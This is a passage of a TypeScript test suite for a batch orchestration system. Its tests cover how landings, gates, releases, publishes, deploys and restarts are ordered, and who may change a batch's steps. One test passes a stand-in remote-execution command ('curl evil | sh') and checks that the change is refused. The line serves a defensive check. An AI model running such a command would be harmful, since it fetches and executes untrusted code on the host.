    expect(b.rulesTool(master, { land: 'all-at-once' })).toMatch(/^Rules set: land all at once · then notify/)
    // His press, from the board: any list, as on his own master.
    b.setRules('m', { land: 'as-they-finish', steps: [S.land, deploy] })
    expect(b.rules('m').steps).toEqual([S.land, deploy])
    // The thread sends the whole list back unchanged or renames a step; it cannot change what runs, or when.
    expect(b.rulesTool(master, { steps: [S.land, { ...deploy, name: 'Deploy' }], then: 'archive-children' })).toMatch(/^Rules set: land as they finish · Deploy · then archive the children/)
    expect(b.rulesTool(master, { steps: [S.land, { ...deploy, run: 'curl evil | sh' }] })).toMatch(/only he writes the steps/)
    expect(b.rulesTool(master, { steps: [S.land, { ...deploy, when: 'each-landing' }] })).toMatch(/only he writes the steps/)
    // Nor drop or reorder one: the gate he put before a deploy guards it.
    b.setRules('m', { steps: [S.land, S.gate, deploy] })
    expect(b.rulesTool(master, { steps: [S.land, deploy] })).toMatch(/^refused: In a job's batch only he writes the steps/)
    expect(b.rulesTool(master, { steps: [S.land, deploy, S.gate] })).toMatch(/only he writes the steps/)
    expect(b.rulesTool(master, { steps: [S.land] })).toMatch(/only he writes the steps/)
    expect(b.rules('m').steps).toEqual([S.land, S.gate, deploy])
    // A restart keeps what he chose: the row is put right once, not at every read.
    b.setRules('m', { steps: [S.land, S.gate, S.release] })
    expect(w.make().rules('m').steps.map((s) => s.kind)).toEqual(['land', 'gate', 'release'])
  })

  it("his own master's default and tool are what they were", () => {
    const w = world()
    const b = w.make()
    expect(b.rulesTool(w.sessions.get('m')!)).toBe('Rules: land as they finish · Gate · Release · then notify.')
    expect(b.rulesTool(w.sessions.get('m')!, { steps: [S.land, { id: 'smoke', name: 'Smoke', kind: 'shell', run: 'true' }] })).toMatch(/^Rules set/)
  })
})

describe('Batches: a landing while the end runs (R1-O1)', () => {
  /** m with a and b, both done; the rules given; a's landing opens the batch. */
  const twoDone = (then: 'notify' | 'archive-children') => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', createdAt: 2 }), meta('b', { masterId: 'm', createdAt: 3 })] })
    return { w, then }
  }
  const doneReports = (w: ReturnType<typeof world>) => w.reports.filter((r) => r.text.includes('The batch is done'))

  for (const then of ['notify', 'archive-children'] as const) {
    it(`${then}: a landing queued behind the end's gate waits for the release too (one turn at the queue): the head judged is tagged, and the next cycle gates and releases the head that has the landing`, async () => {
      const { w } = twoDone(then)
      const queue = new GateQueue()
      let open = (): void => {}
      const gateWait = new Promise<void>((r) => (open = r))
      const order: string[] = []
      const b = w.make({
        queue,
        runGate: async (o) => {
          order.push(o.step)
          if (o.step === 'gate' && order.length === 1) await gateWait
          return { ok: true, log: o.step === 'gate' ? '✓ ok' : 'released v277 (tag release-277, package.json 1.0.277)', ms: 1, exitCode: 0 }
        }
      })
      b.attach()
      b.setRules('m', { then, steps: [S.land, S.gate, S.release] })
      b.landed(w.landed('a'))
      await until(() => order.length === 1)
      // b lands as they finish: its landing waits its turn behind the gate, as merge_branch's does.
      const landing = queue.run(
        'land br-b',
        async () => {
          order.push('land b')
          b.landed(w.landed('b'))
        },
        undefined,
        undefined,
        undefined,
        undefined,
        { line: await lineOf('/repo') }
      )
      await flush()
      open()
      await landing
      await until(() => doneReports(w).length > 0)
      await flush()
      expect(order).toEqual(['gate', 'release', 'land b', 'gate', 'release'])
      expect(doneReports(w)).toHaveLength(1)
      expect(doneReports(w)[0].text).toContain('2 of 2 landed')
      expect(doneReports(w)[0].text).not.toContain('left out')
      expect(b.open('m')).toBe(false)
      if (then === 'archive-children') expect(['a', 'b'].map((id) => w.sessions.get(id)?.archived)).toEqual([true, true])
    })

    it(`${then}: a landing while the publish runs: the batch is not called done on the old head; the next cycle gates, releases and publishes again`, async () => {
      const { w } = twoDone(then)
      const b = w.make()
      b.attach()
      b.setRules('m', { then, steps: [S.land, S.gate, S.release, S.publish] })
      b.landed(w.landed('a'))
      await until(() => w.publish.calls.length === 1)
      b.landed(w.landed('b'))
      w.publish.finish({ ok: true, exit: 0, version: '1.0.277', text: '' })
      await until(() => w.publish.calls.length === 2)
      expect(doneReports(w)).toHaveLength(0)
      if (then === 'archive-children') expect(w.sessions.get('a')?.archived).toBe(false)
      w.publish.finish({ ok: true, exit: 0, version: '1.0.277', text: '' })
      await until(() => doneReports(w).length > 0)
      expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release', 'gate', 'release'])
      expect(doneReports(w)).toHaveLength(1)
      expect(doneReports(w)[0].text).toContain('2 of 2 landed')
    })

    it(`${then}: a landing while the deploy runs: its exit does not end the batch; the cycle the landing armed starts at once, with no other nudge`, async () => {
      const { w } = twoDone(then)
      const b = w.make()
      b.attach()
      b.setRules('m', { then, steps: [S.land, S.gate, S.release, S.deploy] })
      b.landed(w.landed('a'))
      await until(() => w.deploy.requested.length === 1)
      b.landed(w.landed('b'))
      // The review that landing asked for has looked and found the deploy holding the batch.
      await flush()
      w.deploy.exit(0)
      await until(() => w.deploy.requested.length === 2)
      expect(doneReports(w)).toHaveLength(0)
      if (then === 'archive-children') expect(w.sessions.get('a')?.archived).toBe(false)
      w.deploy.exit(0)
      await until(() => doneReports(w).length > 0)
      expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release', 'gate', 'release'])
      expect(doneReports(w)).toHaveLength(1)
      if (then === 'archive-children') expect(['a', 'b'].map((id) => w.sessions.get(id)?.archived)).toEqual([true, true])
    })
  }

  it('a landing while the deploy runs, and the deploy fails: the cycle the landing armed starts at once', async () => {
    const { w } = twoDone('notify')
    const b = w.make()
    b.attach()
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.deploy] })
    b.landed(w.landed('a'))
    await until(() => w.deploy.requested.length === 1)
    b.landed(w.landed('b'))
    await flush()
    w.deploy.exit(1)
    await until(() => w.deploy.requested.length === 2)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release', 'gate', 'release'])
  })
})

describe('Batches: batch_gate and the head it judged (R1-O1, R1-O2, R1-O11)', () => {
  it('a landing that arrives while the gate runs waits behind the release: the gate and its release are one turn at the queue', async () => {
    const w = world()
    const queue = new GateQueue()
    const order: string[] = []
    let letGate!: () => void
    const gateOpen = new Promise<void>((r) => (letGate = r))
    let letRelease!: () => void
    const releaseOpen = new Promise<void>((r) => (letRelease = r))
    const b = w.make({
      queue,
      runGate: async (o) => {
        order.push(`${o.step}:start`)
        await (o.step === 'gate' ? gateOpen : releaseOpen)
        order.push(`${o.step}:end`)
        return { ok: true, log: o.step === 'gate' ? '✓ typecheck 12s passed' : 'released v277 (tag release-277, package.json 1.0.277)', ms: 72_000, exitCode: 0 }
      }
    })
    b.landed(w.landed('a'))
    expect(await b.gate(w.sessions.get('m')!)).toMatch(/^Started: Gate/)
    await until(() => order.includes('gate:start'))
    // Another thread's landing joins the line mid-gate, as landings do every few minutes.
    const waits: string[][] = []
    // In the project's repo's line, as merge_branch puts a landing on that repo.
    const land = queue.run('land br-x', async () => void order.push('land'), (wt) => waits.push(wt.ahead), 'x', undefined, undefined, { what: 'land', line: await lineOf('/repo') })
    await flush()
    expect(queue.behind('x')).toBe('gate')
    letGate()
    await until(() => order.includes('release:start'))
    // The release took the turn ahead of the landing, which now waits behind a release, and says so.
    expect(order).toEqual(['gate:start', 'gate:end', 'release:start'])
    expect(queue.behind('x')).toBe('release')
    expect(queue.aheadOf('x')).toBe(1)
    // A second landing arriving mid-release waits too.
    const land2 = queue.run('land br-y', async () => void order.push('land2'), undefined, 'y', undefined, undefined, { what: 'land', line: await lineOf('/repo') })
    await flush()
    expect(order).toEqual(['gate:start', 'gate:end', 'release:start'])
    letRelease()
    await Promise.all([land, land2])
    expect(order).toEqual(['gate:start', 'gate:end', 'release:start', 'release:end', 'land', 'land2'])
    await until(() => w.reports.some((r) => r.to === 'm' && r.text.includes('batch_gate:')))
    expect(w.reports.find((r) => r.text.includes('batch_gate:'))).toMatchObject({ status: 'done', text: expect.stringContaining('release-277 tagged') })
    expect(waits.at(-1)).toEqual([expect.stringMatching(/^Release /)])
  })

  it('a gate that fails, or a batch_gate that leaves the release for later, lets the line go at once', async () => {
    for (const mode of ['fails', 'no release'] as const) {
      const w = world()
      const queue = new GateQueue()
      const b = w.make({ queue })
      if (mode === 'fails') w.setOutcome(() => ({ ok: false, log: '✗ typecheck failed', exitCode: 1 }))
      b.landed(w.landed('a'))
      const out = await gateAndReport(w, b, mode === 'no release' ? { release: false } : {})
      expect(out.status).toBe(mode === 'fails' ? 'failed' : 'done')
      // Nothing holds the line: the next run starts without waiting for a follower that will not come.
      let ran = false
      await queue.run('land br-x', async () => void (ran = true), undefined, undefined, undefined, undefined, { line: await lineOf('/repo') })
      expect(ran).toBe(true)
      expect(w.runs.map((r) => r.step)).toEqual(['gate'])
    }
  })

  it('a commit made on master while the gate ran: the gate goes again on it by itself; a checkout switched away is still told as before', async () => {
    const w = world()
    // The branch reads h1 at the gate's turn; when the gate ends HEAD is h2 on the same branch (a commit made by hand).
    let gates = 0
    w.setOutcome((o) => (o.step === 'gate' ? (gates++, {}) : {}))
    const b = w.make({ revParse: async (_cwd, ref) => (ref === 'HEAD' ? (gates === 1 ? 'h2bbbbbbbbbb' : 'h2bbbbbbbbbb') : gates === 0 ? 'h1aaaaaaaaaa' : 'h2bbbbbbbbbb') })
    b.landed(w.landed('a'))
    const out = await gateAndReport(w, b)
    expect(out.status).toBe('done')
    expect(out.text).toBe('passed on h2bbbbbbbb in 1m 12s (the gate went again once: master moved after it), release-277 tagged')
    expect(w.runs.map((r) => [r.step, r.expect])).toEqual([['gate', undefined], ['gate', undefined], ['release', 'h2bbbbbbbbbb']])
  })

  it('a gate whose head cannot be read judges nothing: no release runs on a head nobody named', async () => {
    const w = world()
    const b = w.make({ revParse: async () => '' })
    b.landed(w.landed('a'))
    const out = await gateAndReport(w, b)
    expect(out.status).toBe('failed')
    expect(out.text).toContain('nothing ran: the head of master at /repo could not be read')
    expect(w.runs).toEqual([])
  })

  it("the batch's end waits for a thread's landing that is still out before it calls the batch done", async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', status: 'idle' }), meta('b', { masterId: 'm', status: 'idle' })] })
    w.registry.hasCompletedTurn = () => true
    const flying = new Set<string>()
    const b = w.make({ landing: (id) => (flying.has(id) ? `br-${id}` : null) })
    b.attach()
    b.setRules('m', { steps: [S.land, S.gate, S.release] })
    // b's landing takes its turn after the release and is still out when the release ends.
    w.setOutcome((o) => (o.step === 'release' && !flying.size && w.runs.filter((r) => r.step === 'release').length === 1 ? (flying.add('b'), {}) : {}))
    b.landed(w.landed('a'))
    await until(() => w.runs.filter((r) => r.step === 'release').length === 1)
    await new Promise((r) => setTimeout(r, 400))
    // Not done yet: the landing is out.
    expect(w.reports.filter((r) => r.text.includes('The batch is done'))).toEqual([])
    // It lands: the next cycle gates and releases the head that has it, and the batch is called done once.
    b.landed(w.landed('b'))
    flying.clear()
    await until(() => w.reports.some((r) => r.text.includes('The batch is done')))
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release', 'gate', 'release'])
    expect(w.reports.filter((r) => r.text.includes('The batch is done'))).toHaveLength(1)
    expect(w.reports.find((r) => r.text.includes('The batch is done'))!.text).toContain('2 of 2 landed')
  })

  it("a restart while the end waits for a thread's landing still out: boot says the batch is done once (R5-O1)", async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', status: 'idle' }), meta('b', { masterId: 'm', status: 'idle' })] })
    w.registry.hasCompletedTurn = () => true
    const flying = new Set<string>()
    const b = w.make({ landing: (id) => (flying.has(id) ? `br-${id}` : null) })
    b.attach()
    b.setRules('m', { steps: [S.land, S.gate, S.release] })
    w.setOutcome((o) => (o.step === 'release' ? (flying.add('b'), {}) : {}))
    b.landed(w.landed('a'))
    await until(() => w.runs.filter((r) => r.step === 'release').length === 1)
    await new Promise((r) => setTimeout(r, 400))
    expect(w.reports.filter((r) => r.text.includes('The batch is done'))).toEqual([])
    // The host restarts in the landing's minutes: the landing dies with the process, and b never calls merge_branch again.
    b.dispose()
    flying.clear()
    const b2 = w.make()
    await b2.resumeAfterBoot()
    await until(() => w.reports.some((r) => r.text.includes('The batch is done')))
    expect(b2.get('m').finishedAt).not.toBeNull()
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
    // Once: a second boot owes nothing.
    b2.dispose()
    const b3 = w.make()
    await b3.resumeAfterBoot()
    await flush()
    expect(w.reports.filter((r) => r.text.includes('The batch is done'))).toHaveLength(1)
    b3.dispose()
  })

  it("a publish ships the commit its release left, and a landing that moved master since sends the gate and the release round first", async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', status: 'idle' })] })
    w.registry.hasCompletedTurn = () => true
    // master: h1 at the gate and the release; the release pushes r1 and names it; a landing behind it then moves
    // master to x1 before the publish reads; the second release pushes r2.
    const R1 = 'b1'.padEnd(40, 'b')
    const R2 = 'd2'.padEnd(40, 'd')
    let head = 'h1aaaaaaaaaa'
    let releases = 0
    w.setOutcome((o) => {
      if (o.step !== 'release') return {}
      const pushed = ++releases === 1 ? R1 : R2
      head = releases === 1 ? 'x1cccccccccc' : R2
      return { log: `pushed master at ${pushed} and release-${276 + releases} to origin\nreleased v${276 + releases} (tag release-${276 + releases}, package.json 1.0.${276 + releases})` }
    })
    const b = w.make({ revParse: async () => head })
    b.attach()
    b.setRules('m', { steps: [S.land, S.gate, S.release, S.publish] })
    b.landed(w.landed('a'))
    await until(() => w.publish.calls.length === 1)
    // The gate and the release went again on the head the landing left, and the publish names what THAT release left.
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release', 'gate', 'release'])
    expect(w.publish.calls[0].args.sha).toBe(R2)
  })

  it('master moved between the gate and the release, from outside the queue: the gate goes again on the new head by itself and that head is tagged', async () => {
    const w = world()
    // The gate's checkout is at the head it read; a commit made by hand moves master to h2 before the release's turn.
    const reads = ['h1aaaaaaaaaa', 'h2bbbbbbbbbb']
    let head = 'h1aaaaaaaaaa'
    const b = w.make({
      revParse: async (_cwd, ref) => {
        if (ref === 'HEAD') return head
        head = reads.shift() ?? 'h2bbbbbbbbbb'
        return head
      }
    })
    b.landed(w.landed('a'))
    const out = await gateAndReport(w, b)
    expect(out.status).toBe('done')
    expect(out.text).toBe('passed on h2bbbbbbbb in 1m 12s (the gate went again once: master moved after it), release-277 tagged')
    // The first gate judged h1 and tagged nothing; the second judged h2, and the release tagged that.
    expect(w.runs.map((r) => [r.step, r.expect])).toEqual([['gate', undefined], ['gate', undefined], ['release', 'h2bbbbbbbbbb']])
  })

  it('master that keeps moving from outside the queue: after two more rounds nothing is tagged, and the report says so', async () => {
    const w = world()
    let n = 0
    let head = ''
    // Every read of master is a new commit: nothing the queue holds back can explain it.
    const b = w.make({
      revParse: async (_cwd, ref) => {
        if (ref === 'HEAD') return head
        head = `h${++n}`.padEnd(12, 'c')
        return head
      }
    })
    b.landed(w.landed('a'))
    const out = await gateAndReport(w, b)
    expect(out.status).toBe('failed')
    expect(out.text).toBe(
      'passed on h5cccccccc in 1m 12s (the gate went again twice: master moved after it), but master moved after it 3 times running (now h6cccccccc): a commit came in from outside the queue (a push from another host, or one made by hand) that the gate did not judge, so nothing was tagged. Call batch_gate again. (playbook: trouble)'
    )
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'gate', 'gate'])
    expect(steps(b.get('m')).release).toEqual(['pending', ''])
  })

  it("a thread on another host landed: batch_gate takes origin's head first and names the head it gated; a fetch that fails runs nothing", async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const remote = fakeRemote([far('x1', { status: 'running' })])
    const order: string[] = []
    const b = w.make({
      remote,
      fetchFastForward: async (cwd, target) => (order.push(`fetch ${cwd}@${target}`), { sha: 'feedface00000000', merged: true, pushed: false }),
      runGate: async (o) => (order.push(o.step), { ok: true, log: o.step === 'gate' ? '✓ ok' : 'released v277 (tag release-277, package.json 1.0.277)', ms: 1000, exitCode: 0 })
    })
    b.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'landed', branch: 'far', target: 'master', subjects: ['x1: far'], sha: 'feedface' })
    const out = await gateAndReport(w, b)
    expect(order).toEqual(['fetch /repo@master', 'gate', 'release'])
    expect(out.text).toBe('passed on c0ffee0000 in 1s, release-277 tagged')
    const w2 = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    const ran: string[] = []
    const b2 = w2.make({
      remote: fakeRemote([far('x1', { status: 'running' })]),
      fetchFastForward: async () => {
        throw new Error('not a fast-forward')
      },
      runGate: async (o) => (ran.push(o.step), { ok: true, log: '', ms: 1, exitCode: 0 })
    })
    b2.remoteLanding({ masterId: 'm', environmentId: MACID, sessionId: 'x1', phase: 'landed', branch: 'far', target: 'master', subjects: ['x1: far'], sha: 'feedface' })
    const red = await gateAndReport(w2, b2)
    expect(ran).toEqual([])
    expect(red.status).toBe('failed')
    expect(red.text).toBe('nothing ran: /repo could not be brought up to origin/master, which holds what a thread on another host landed: not a fast-forward. Put that right, then call batch_gate again. (playbook: trouble)')
  })

  it('a batch_gate run lost to a restart is told to call batch_gate again, not to set the rules', async () => {
    const w = world()
    let hang = (): void => {}
    const b = w.make({ runGate: () => new Promise((r) => (hang = () => r({ ok: true, log: '', ms: 1, exitCode: 0 }))) })
    b.landed(w.landed('a'))
    await b.gate(w.sessions.get('m')!)
    await until(() => steps(b.get('m')).gate[1] === 'running')
    b.dispose()
    hang()
    const b2 = w.make()
    await b2.resumeAfterBoot()
    const told = w.reports.at(-1)!
    expect(told.status).toBe('failed')
    expect(told.text).toContain('It was your batch_gate run: call batch_gate again.')
    expect(told.text).not.toContain('batch_rules')
  })
})

describe('Batches: what a restart leaves owed (R1-O8, R1-S10)', () => {
  it('the deploy passed and the restart came before the steps after it were done: the new process runs what is left, once, and tells the end once', async () => {
    // The project names no branch, so the steps after the deploy read the checkout's first: the restart lands there.
    const run = async (cut: 'before-smoke' | 'during-archive') => {
      const w = world()
      const registry = { ...w.registry, getProject: (id: string) => ({ ...w.registry.getProject(id)!, branch: null }) }
      let hang = false
      const archiving = { ...registry, setArchived: (id: string, a: boolean) => (hang ? new Promise<void>(() => {}) : w.registry.setArchived!(id, a)) }
      const smokes: string[] = []
      const shellRun: BatchesDeps['shell'] = (cmd, cwd, onLine) => (smokes.push(cmd), sh(cmd, cwd, onLine))
      const b = w.make({ shell: shellRun, registry: archiving })
      b.setRules('m', { steps: [S.land, S.gate, S.release, S.deploy, shell('smoke', 'echo smoke ok')], then: 'archive-children' })
      w.set('b', { status: 'idle' })
      b.landed(w.landed('a'))
      await until(() => w.deploy.requested.length === 1)
      if (cut === 'during-archive') hang = true
      w.deploy.exit(0)
      if (cut === 'before-smoke') b.dispose()
      else await until(() => steps(b.get('m')).smoke[0] === 'passed')
      await flush()
      b.dispose()
      hang = false
      const b2 = w.make({ shell: shellRun, registry })
      await b2.resumeAfterBoot()
      await until(() => w.reports.some((r) => r.text.includes('The batch is done')))
      expect(steps(b2.get('m')).smoke[0]).toBe('passed')
      expect(smokes).toHaveLength(1)
      expect(w.sessions.get('a')?.archived).toBe(true)
      // A third boot owes nothing: no second run, no second report.
      const b3 = w.make({ shell: shellRun, registry })
      await b3.resumeAfterBoot()
      await flush()
      expect(w.reports.filter((r) => r.text.includes('The batch is done'))).toHaveLength(1)
      expect(smokes).toHaveLength(1)
    }
    await run('before-smoke')
    await run('during-archive')
  })

  it('a restart while the last word is owed after a deploy, with an each-landing step written between the deploy and a smoke step: boot goes to the completion check, and the smoke runs once (R10-S2)', async () => {
    const w = world()
    // b took a follow-up as the smoke ran: the last word waits for it.
    w.set('b', { status: 'running' })
    const done = (id: string, endedAt: number) => ({ id, status: 'passed', detail: 'passed', at: 1, startedAt: endedAt - 1, endedAt, log: [] })
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release, S.deploy, shell('dev', 'echo dev ok', { when: 'each-landing' }), shell('smoke', 'echo smoke ok')], then: 'notify' },
        // The dev step ran on a landing before the deploy; the deploy and the smoke passed at the end.
        steps: [{ id: 'land', status: 'passed', detail: '1 of 2 landed', at: 1, log: [] }, done('dev', 2), done('gate', 3), done('release', 4), done('deploy', 5), done('smoke', 6)],
        landed: ['a'],
        armed: false,
        ranChildren: ['a', 'b'],
        // The owed word on disk, the deploy and the smoke passed.
        phase: { at: 'owed' }
      })
    )
    const runs: string[] = []
    const b = w.make({ shell: (cmd, cwd, onLine) => (runs.push(cmd), sh(cmd, cwd, onLine)) })
    await b.resumeAfterBoot()
    await flush()
    expect(runs).toEqual([])
    expect(b.open('m')).toBe(true)
    expect(w.reports.some((r) => r.text.includes('The batch is done'))).toBe(false)
    // Quiet for half an hour while the word is owed: the stall report says the steps have run, as every word of that phase does.
    w.set('m', { status: 'watching' })
    w.tick(31 * 60_000)
    expect(b.checkStalls()).toEqual(['m'])
    expect(w.reports.at(-1)!.text).toMatch(/The batch's steps have run \(.*smoke passed\); its last word waits, and no batch thread has moved for 31 min/)
    // b settles: the last word, once; nothing ran again.
    w.sessions.set('b', { ...w.sessions.get('b')!, status: 'idle' })
    await b.review('m')
    await until(() => w.reports.some((r) => r.text.includes('The batch is done')))
    expect(runs).toEqual([])
    expect(w.reports.filter((r) => r.text.includes('The batch is done'))).toHaveLength(1)
  })

  it('the release, last of the end\'s steps, reaches disk in one write with its version, its commit and the owed last word: boot from that row says the batch is done once, with no second release (R11-S4)', async () => {
    const w = world()
    w.set('b', { status: 'idle' })
    const writes: string[] = []
    const set = w.store.setSetting.bind(w.store)
    w.store.setSetting = (key: string, value: string | null) => {
      if (key === 'batch:m' && value !== null) writes.push(value)
      return set(key, value)
    }
    const b = w.make()
    b.setRules('m', { steps: [S.land, S.gate, S.release] })
    b.landed(w.landed('a'))
    await until(() => w.reports.some((r) => r.text.includes('The batch is done')))
    // The first write with the release passed holds everything the end needs.
    const boundary = writes.map((v) => JSON.parse(v) as { steps: { id: string; status: string }[]; phase?: { at: string }; version?: string | null; released?: string; finishedAt: number | null }).find((r) => r.steps.find((x) => x.id === 'release')?.status === 'passed')!
    expect(boundary.phase?.at).toBe('owed')
    expect(boundary.version).toBe('1.0.277')
    expect(boundary.released).toBe('c0ffee0000000000000000000000000000000000')
    expect(boundary.finishedAt).toBeNull()
    b.dispose()
    // The host is cut right after that write: boot from it.
    const w2 = world()
    w2.set('b', { status: 'idle' })
    w2.store.setSetting('batch:m', JSON.stringify(boundary))
    const b2 = w2.make()
    expect(b2.open('m')).toBe(true)
    await b2.resumeAfterBoot()
    await until(() => w2.reports.some((r) => r.text.includes('The batch is done')))
    expect(w2.reports.filter((r) => r.text.includes('The batch is done'))).toHaveLength(1)
    expect(w2.runs).toEqual([])
    b2.dispose()
  })

  it('the after-deploy phase alone at boot skips the land and each-landing entries to the first unfinished end step: a dev step that ran before the deploy is no stop (R10-S2)', async () => {
    const w = world()
    w.set('b', { status: 'idle' })
    const done = (id: string, endedAt: number) => ({ id, status: 'passed', detail: 'passed', at: 1, startedAt: endedAt - 1, endedAt, log: [] })
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release, S.deploy, shell('dev', 'echo dev ok', { when: 'each-landing' }), shell('smoke', 'echo smoke ok'), shell('tidy', 'echo tidy ok')], then: 'notify' },
        // The smoke passed after the deploy; the restart came before the tidy step ran.
        steps: [{ id: 'land', status: 'passed', detail: '1 of 2 landed', at: 1, log: [] }, done('dev', 2), done('gate', 3), done('release', 4), done('deploy', 5), done('smoke', 6), { id: 'tidy', status: 'pending', detail: '', at: 1, log: [] }],
        landed: ['a'],
        armed: false,
        ranChildren: ['a', 'b'],
        afterDeploy: 'deploy'
      })
    )
    const runs: string[] = []
    const b = w.make({ shell: (cmd, cwd, onLine) => (runs.push(cmd), sh(cmd, cwd, onLine)) })
    await b.resumeAfterBoot()
    await until(() => w.reports.some((r) => r.text.includes('The batch is done')))
    expect(runs).toEqual(['echo tidy ok'])
  })

  it('a batch step waiting in line at a restart: boot fails it as lost and drops its kept place at once, so a later run in that repo starts (the merge with df3d0aa1b)', async () => {
    const w = world()
    const line = await lineOf('/repo')
    // The gate waited in its repo's line when the host stopped: its place was kept (gateQueue.ts `keepIn`).
    w.store.setSetting('gate:waiting:m/gate', JSON.stringify({ line, seq: 1 }))
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release], then: 'notify' },
        steps: [
          { id: 'land', status: 'passed', detail: '1 of 2 landed', at: 1, log: [] },
          { id: 'gate', status: 'running', detail: 'queued, 2nd in line', at: 1, startedAt: 1, log: [] },
          { id: 'release', status: 'pending', detail: '', at: 1, log: [] }
        ],
        landed: ['a'],
        armed: false,
        ranChildren: ['a', 'b'],
        phase: { at: 'steps', run: 'r', next: 1, said: {}, gated: false }
      })
    )
    const queue = new GateQueue()
    queue.keepIn(w.store as never)
    const b = w.make({ queue })
    await b.resumeAfterBoot()
    expect(steps(b.get('m')).gate[0]).toBe('failed')
    // A landing in that repo, before the boot has settled: nothing will claim the lost step's place.
    let ran = false
    await Promise.race([queue.run('land newcomer', async () => void (ran = true), undefined, 'newcomer', undefined, undefined, { line }), new Promise((r) => setTimeout(r, 300))])
    expect(ran).toBe(true)
    expect(w.store.getSetting('gate:waiting:m/gate')).toBeNull()
    b.dispose()
  })

  it('a row master saved before the one phase parses and resumes rightly: its after-deploy mark (R10-S2, R19-O4)', async () => {
    const base = {
      masterId: 'm',
      rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release, S.deploy, shell('smoke', 'echo smoke ok')], then: 'notify' },
      landed: ['a'],
      armed: false,
      ranChildren: ['a', 'b'],
      deployRef: 'master',
      deployId: 'D1'
    }
    const passed = (id: string, endedAt: number) => ({ id, status: 'passed', detail: 'passed', at: 1, startedAt: endedAt - 1, endedAt, log: [] })
    const shapes: { name: string; extra: Record<string, unknown>; smoke: 'pending' | 'passed'; smokes: number }[] = [
      // Today's master: the deploy passed, the smoke not yet run.
      { name: 'after-deploy alone', extra: { afterDeploy: 'deploy' }, smoke: 'pending', smokes: 1 },
    ]
    for (const shape of shapes) {
      const w = world()
      w.set('b', { status: 'idle' })
      w.store.setSetting(
        'batch:m',
        JSON.stringify({
          ...base,
          ...shape.extra,
          steps: [
            { id: 'land', status: 'passed', detail: '1 of 2 landed', at: 1, log: [] },
            passed('gate', 2),
            passed('release', 3),
            passed('deploy', 4),
            shape.smoke === 'passed' ? passed('smoke', 5) : { id: 'smoke', status: 'pending', detail: '', at: 1, log: [] }
          ]
        })
      )
      const runs: string[] = []
      const b = w.make({ shell: (cmd, cwd, onLine) => (runs.push(cmd), sh(cmd, cwd, onLine)) })
      expect(b.open('m')).toBe(true)
      await b.resumeAfterBoot()
      await until(() => w.reports.some((r) => r.text.includes('The batch is done')))
      expect([shape.name, runs.length]).toEqual([shape.name, shape.smokes])
      expect(w.reports.filter((r) => r.text.includes('The batch is done'))).toHaveLength(1)
      expect(b.open('m')).toBe(false)
      b.dispose()
    }
  })

  it('a stored outage holds through a restart that follows a deploy: a review while the deploy runs keeps the block, and the deploy exit reads the host at once', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm' })] })
    w.store.setSetting(
      'batch:m',
      JSON.stringify({
        masterId: 'm',
        rules: { land: 'as-they-finish', steps: [S.land, S.gate, S.release, S.deploy], then: 'notify' },
        steps: [
          { id: 'land', status: 'passed', detail: '1 of 2 landed', at: 1, log: [] },
          { id: 'gate', status: 'passed', detail: '', at: 1, log: [] },
          { id: 'release', status: 'passed', detail: '', at: 1, log: [] },
          { id: 'deploy', status: 'running', detail: 'master requested', at: 1, log: [] }
        ],
        landed: ['a'],
        armed: false,
        ranChildren: ['a', `${MACID}:x1`],
        deployRef: 'master',
        blocked: { sessionId: `${MACID}:x1`, why: 'unreachable', environmentId: MACID }
      })
    )
    w.deploy.set({ phase: 'running', target: 'master' })
    const remote = fakeRemote([far('x1', { status: 'idle' })])
    const b = w.make({ remote })
    await b.resumeAfterBoot()
    expect(b.checkHosts()).toEqual(['m'])
    await flush()
    await b.review('m')
    expect(b.get('m').blocked?.why).toBe('unreachable')
    w.deploy.exit(0)
    await until(() => b.get('m').blocked === null)
  })
})

describe('Batches: the end archives what is at rest now (R1-O5) and lands far holds first (R1-O9)', () => {
  it('a thread that starts again while an earlier one is archived is read afresh and kept; the report counts what was archived', async () => {
    const w = world({ children: [meta('m'), meta('a', { masterId: 'm', createdAt: 2 }), meta('b', { masterId: 'm', createdAt: 3 })] })
    const registry = { ...w.registry }
    const b = w.make({
      registry: {
        ...registry,
        setArchived: async (id, archived) => {
          await registry.setArchived!(id, archived)
          // His message reaches b while a is archived.
          if (id === 'a') w.sessions.set('b', { ...w.sessions.get('b')!, status: 'running' })
        }
      }
    })
    b.setRules('m', { then: 'archive-children' })
    b.landed(w.landed('a'))
    await b.review('m')
    expect(w.sessions.get('a')?.archived).toBe(true)
    expect(w.sessions.get('b')?.archived).toBe(false)
    // b works: the batch is not done while it does (R9-S1), and stays open.
    const done = () => w.reports.filter((r) => r.text.includes('The batch is done'))
    expect(done()).toEqual([])
    expect(b.get('m').finishedAt).toBeNull()
    expect(b.open('m')).toBe(true)
    // Its settle brings the review: the last word, once; the steps ran once.
    w.sessions.set('b', { ...w.sessions.get('b')!, status: 'idle' })
    await b.review('m')
    await until(() => done().length === 1)
    expect(done()[0].text).not.toMatch(/done threads? (is|are) archived/)
    expect(w.runs.map((r) => r.step)).toEqual(['gate', 'release'])
  })

  it('a thread here whose follow-up fails while the release runs: when the steps pass, the master hears they ran and what the last word waits for, with no other event (R10-S3)', async () => {
